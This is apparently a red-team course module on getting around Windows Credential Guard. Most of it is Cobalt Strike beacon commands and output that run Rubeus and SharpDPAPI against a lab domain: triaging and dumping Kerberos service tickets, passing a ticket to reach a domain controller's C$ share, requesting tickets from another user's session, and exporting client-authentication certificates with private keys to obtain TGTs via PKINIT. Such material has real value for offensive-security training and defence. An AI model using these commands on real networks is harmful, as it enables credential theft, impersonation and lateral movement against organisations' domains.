# Alternate Tradecraft

As previously stated, VBS is a security boundary so we shouldn't expect to be able to extract TGTs (or their session keys) from LSAIso.  Any [vulnerabilities](https://www.netspi.com/blog/technical-blog/adversary-simulation/cve-2025-21299-cve-2025-29809-unguarding-microsoft-credential-guard/) that allow this will be quickly patched.  As an operator, your best bet is to lean into credential access tactics that aren't protected by Credential Guard.

These include:

- Kerberos service tickets.
- Credentials captured via a keylogger.
- Local accounts (i.e. the SAM database).
- Domain cached credentials.
- Credentials stored by 3rd party apps.
- Client authentication certificates.

## Extracting service tickets

Because service tickets are not protected by Credential Guard, they can be extracted from memory and re-used without any restriction.  For example, if we triage a host and see a cached service ticket of a privileged user:

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe triage

Action: Triage Kerberos Tickets (All Users)

[*] Current LUID    : 0x77a21

 ------------------------------------------------------------------------------------------------------------
 | LUID     | UserName                    | Service                                   | EndTime             |
 ------------------------------------------------------------------------------------------------------------
 | 0x422abf | Administrator @ CONTOSO.COM | krbtgt/CONTOSO.COM                        | 05/09/2025 00:21:58 |
 | 0x422abf | Administrator @ CONTOSO.COM | cifs/lon-dc-1                             | 05/09/2025 00:21:58 |
 | 0x422abf | Administrator @ CONTOSO.COM | ProtectedStorage/lon-dc-1.contoso.com     | 05/09/2025 00:21:58 |
 | 0x422abf | Administrator @ CONTOSO.COM | cifs/lon-dc-1.contoso.com                 | 05/09/2025 00:21:58 |
 | 0x422abf | Administrator @ CONTOSO.COM | LDAP/lon-dc-1.contoso.com/contoso.com     | 05/09/2025 00:21:58 |

 ...
```

We could specifically pull the CIFS ticket:

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x422abf /service:cifs /nowrap

Action: Dump Kerberos Ticket Data (All Users)

[*] Target service  : cifs
[*] Target LUID     : 0x422abf
[*] Current LUID    : 0x77a21

  UserName                 : Administrator
  Domain                   : CONTOSO
  LogonId                  : 0x422abf
  UserSID                  : S-1-5-21-773600054-2680648724-1199926119-500
  AuthenticationPackage    : Kerberos
  LogonType                : Interactive
  LogonTime                : 04/09/2025 14:21:58
  LogonServer              : LON-DC-1
  LogonServerDNSDomain     : CONTOSO.COM
  UserPrincipalName        : Administrator@contoso.com

    ServiceName              :  cifs/lon-dc-1
    ServiceRealm             :  CONTOSO.COM
    UserName                 :  Administrator (NT_PRINCIPAL)
    UserRealm                :  CONTOSO.COM
    StartTime                :  04/09/2025 14:22:04
    EndTime                  :  05/09/2025 00:21:58
    RenewTill                :  11/09/2025 14:21:58
    Flags                    :  name_canonicalize, ok_as_delegate, pre_authent, renewable, forwardable
    KeyType                  :  aes256_cts_hmac_sha1
    Base64(key)              :  +Nza1gk8vi+NvAvwJS2mwBvyQ8IZPUg3fONGEhrXW6U=
    Base64EncodedTicket   :

      doIGZ[...snip...]tMQ==
```

And then utilize it via pass-the-ticket to access the resource:

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe ptt /ticket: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

[*] Action: Import Ticket
[+] Ticket successfully imported!

beacon> ls \\lon-dc-1\c$

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     08/05/2025 14:27:26   $Recycle.Bin
          dir     08/05/2025 14:24:52   Documents and Settings
          dir     07/05/2025 19:26:39   inetpub
          dir     04/01/2024 08:02:26   PerfLogs
          dir     08/05/2025 14:28:58   Program Files
          dir     08/05/2025 14:29:00   Program Files (x86)
          dir     09/02/2025 12:37:45   ProgramData
          dir     08/05/2025 14:24:58   Recovery
          dir     08/26/2025 14:04:18   System Volume Information
          dir     08/05/2025 15:04:32   Users
          dir     08/28/2025 09:42:29   Windows
 12kb     fil     09/04/2025 06:59:21   DumpStack.log.tmp
 1gb      fil     09/04/2025 06:59:21   pagefile.sys
```

If there's a logon session that contains a TGT but no service tickets that you want (or are useful), the Rubeus `asktgs` command supports a mode of operation to submit a TGS-REQ via the LSA.  In the following example, we see a TGT and a single LDAP service ticket.

```
Action: Triage Kerberos Tickets (All Users)

[*] Current LUID    : 0x10dfc3

 ------------------------------------------------------------------------------------------------------------
 | LUID     | UserName                    | Service                                   | EndTime             |
 ------------------------------------------------------------------------------------------------------------
 | 0xe8e2b  | Administrator @ CONTOSO.COM | krbtgt/CONTOSO.COM                        | 05/11/2025 22:36:22 |
 | 0xe8e2b  | Administrator @ CONTOSO.COM | LDAP/lon-dc-1.contoso.com/contoso.com     | 05/11/2025 22:36:22 |

 ...
```

Running `asktgs` without the `/ticket` parameter, but with the `/luid` parameter, instructs Rubeus to submit the request to the LSA using the TGT in that target session.

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgs /service:cifs/lon-dc-1 /luid:0xe8e2b /nowrap

[*] Action: Ask TGS
[=] Requesting service ticket via LSA authentication package 2 using handle 0x2775300295168

[+] [job 1] received output:
[*] base64(ticket.kirbi):

      doIGZ[...snip...]tMQ==

  ServiceName              :  cifs/lon-dc-1
  ServiceRealm             :  CONTOSO.COM
  UserName                 :  Administrator (NT_PRINCIPAL)
  UserRealm                :  CONTOSO.COM
  StartTime                :  05/11/2025 13:42:25
  EndTime                  :  05/11/2025 22:36:22
  RenewTill                :  12/11/2025 12:36:22
  Flags                    :  name_canonicalize, ok_as_delegate, pre_authent, renewable, forwardable
  KeyType                  :  aes256_cts_hmac_sha1
  Base64(key)              :  YHhHpPyt786DmDpVANbGX+jnGaaae3aY90cUvFyv3vQ=
```

Somewhat obviously, you must be in an elevated context to request tickets from sessions other than your own.

> [!INFO] Info
> Somewhat obviously, you must be in an elevated context to request tickets from sessions other than your own.

## TGTs from plaintext password

If you can obtain the plaintext password of a user (e.g. through keylogging, cracking DCC hashes, or from an insecure app), then `asktgt` will get you a useable TGT despite Credential Guard being in place.  This works because Rubeus sends the AS-REQ directly to the KDC, rather than going through LSA.

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:rsteel /domain:CONTOSO.COM /password:Passw0rd! /enctype:aes256 /nowrap

[*] Action: Ask TGT

[*] Using salt: CONTOSO.COMrsteel
[*] Using aes256_cts_hmac_sha1 hash: 05579261E29FB01F23B007A89596353E605AE307AFCD1AD3234FA12F94EA6960
[*] Building AS-REQ (w/ preauth) for: 'CONTOSO.COM\rsteel'
[*] Using domain controller: 10.10.120.1:88

[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIFk[...snip...]uQ09N

  ServiceName              :  krbtgt/CONTOSO.COM
  ServiceRealm             :  CONTOSO.COM
  UserName                 :  rsteel (NT_PRINCIPAL)
  UserRealm                :  CONTOSO.COM
  StartTime                :  05/11/2025 13:50:52
  EndTime                  :  05/11/2025 23:50:52
  RenewTill                :  12/11/2025 13:50:52
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  aes256_cts_hmac_sha1
  Base64(key)              :  wkykBvPwwQO4aj4cWPKP4a6ONZHNVL5xBoSqpgtFbOY=
  ASREP (key)              :  05579261E29FB01F23B007A89596353E605AE307AFCD1AD3234FA12F94EA6960
```

## PKINIT certificates

User and computer certificates in the Certificate Store are not protected by Credential Guard.  If the environment supports authentication with PKINIT, we can dump these certs and use them to obtain useable TGTs.  This is particularly useful for obtaining TGTs of computer accounts.

Extract user certificates using SharpDPAPI's `certificates /unprotect` command; and computer certificates using the `certificates /machine` command (requires local admin).

```
beacon> execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe certificates /unprotect

[*] Action: Certificate Triage
[*] Using CryptUnprotectData() for decryption.

    Provider GUID    : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
    Master Key GUID  : {1d637303-b2ca-4ecc-b737-ed01047339a8}
    Description      : CryptoAPI Private Key
    algCrypt         : CALG_AES_256 (keyLen 256)
    algHash          : CALG_SHA_512 (32782)
    Salt             : a59f0b5f644f54800947e1693a7e58f93f1af1c148bfe5546812a7ee6486e0f2
    HMAC             : 95cabfbb9c17ee4b2b8c93846b7ea295395a47ed44c143c852b83281282250f5
    Unique Name      : te-User-4019ad3e-4f64-46ea-acd2-c7fc1dc66f28

    Thumbprint       : 54C92B0DF6354C67AC9B71E5A02CC4604F048E52
    Issuer           : CN=root-ca, DC=contoso, DC=com
    Subject          : CN=Robert Steel, CN=Users, DC=contoso, DC=com
    Valid Date       : 04/09/2025 14:23:57
    Expiry Date      : 04/09/2026 14:23:57
    Enhanced Key Usages:
        Encrypting File System (1.3.6.1.4.1.311.10.3.4)
        Secure Email (1.3.6.1.5.5.7.3.4)
        Client Authentication (1.3.6.1.5.5.7.3.2)
         [!] Certificate is used for client auth!

    [*] Private key file c4eefaba9aa8c79791cea722db3b91c9_0d95c638-7707-4091-bc38-56715547dc41 was recovered:

-----BEGIN RSA PRIVATE KEY-----
...snip...
-----END RSA PRIVATE KEY-----
-----BEGIN CERTIFICATE-----
...snip...
-----END CERTIFICATE-----
```

Save the coded certificate and private key to a file, e.g. _rsteel.pem_ and use openssl to convert it to a pfx.

```
$ openssl pkcs12 -in rsteel.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out rsteel.pfx
Enter Export Password: pass123
Verifying - Enter Export Password: pass123

$ cat rsteel.pfx | base64 -w 0
MIINX[...snip...]CCAA=
```

Then use the pfx with Rubeus to request a TGT.  Again, this request is sent straight to the KDC and doesn't go through LSA.

```
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:rsteel /domain:CONTOSO.COM /certificate:MIINX[...snip...]CCAA= /password:pass123 /enctype:aes256 /nowrap

[*] Action: Ask TGT
[*] Using salt: CONTOSO.COMrsteel
[*] Using PKINIT with etype aes256_cts_hmac_sha1 and subject: CN=Robert Steel, CN=Users, DC=contoso, DC=com
[*] Building AS-REQ (w/ PKINIT preauth) for: 'CONTOSO.COM\rsteel'
[*] Using domain controller: 10.10.120.1:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGO[...snip...]uQ09N

  ServiceName              :  krbtgt/CONTOSO.COM
  ServiceRealm             :  CONTOSO.COM
  UserName                 :  rsteel (NT_PRINCIPAL)
  UserRealm                :  CONTOSO.COM
  StartTime                :  04/09/2025 14:48:13
  EndTime                  :  05/09/2025 00:48:13
  RenewTill                :  11/09/2025 14:48:13
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  aes256_cts_hmac_sha1
  Base64(key)              :  /PacIRdvuxFy5+nW7H0ilUT5zTnIRN2evgcz1F+V0nw=
  ASREP (key)              :  6250E247015F4EEB21373E5BE6C2E3A13EA94A108C3FAE0DBEE95BEE095BCA59
```
